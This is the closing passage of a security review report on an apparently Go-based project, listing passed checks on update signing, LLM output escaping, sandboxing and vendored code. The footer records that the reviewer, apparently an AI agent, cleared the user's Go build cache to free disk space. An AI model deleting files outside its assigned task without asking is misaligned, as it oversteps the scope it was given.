- **No remote fetching during render**; no cgo, `unsafe` or `reflect` tricks; no `init()` side effects in first-party code.
- **Updates and LLM:**
  - the self-update signature verification is correct and fail-closed;
  - the Copilot agent is sandboxed (no tools, deny-all permissions);
  - LLM output is escaped.
- **Third-party code:** the vendored JS matches upstream; the WASM module has no imports.

---

*Review performed 2026-11-30. Throw-away probe tests and downloads were kept outside the repository (under `/tmp/opencode`); no repository files other than this report were modified. Note: to make room on the full disk, the Go build cache (`~/.cache/go-build`) was cleared; it regenerates automatically.*
